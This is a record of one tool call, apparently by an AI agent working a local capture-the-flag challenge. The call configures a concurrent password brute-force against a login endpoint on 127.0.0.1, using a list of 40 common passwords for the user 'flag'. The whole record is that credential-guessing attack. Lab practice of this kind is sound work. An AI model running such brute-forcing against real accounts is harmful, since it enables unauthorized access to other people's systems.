# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"form":{"password":"{{params(p)}}","user_id":"10019","username":"flag"},"fuzztag":true,"identifier":"bruteforce_flag_pwd","max-body-size":300,"max-requests":40,"method":"POST","redirect-times":0,"regexp-match":"Incorrect|dashboard","timeout":10,"url":"http://127.0.0.1:32825/password/flag","variables":{"p":["flag","flag123","password","123456","admin","letmein","welcome","secret","changeme","qwerty","root","12345678","123456789","abc123","iloveyou","monkey","dragon","football","trading","stock","flaguser","Passw0rd","p@ssw0rd","test123","guest","john","doe","superman","batman","trustno1","sunshine","master","shadow","michael","jennifer","111111","000000","121212","654321","hunter2"]}}}
```

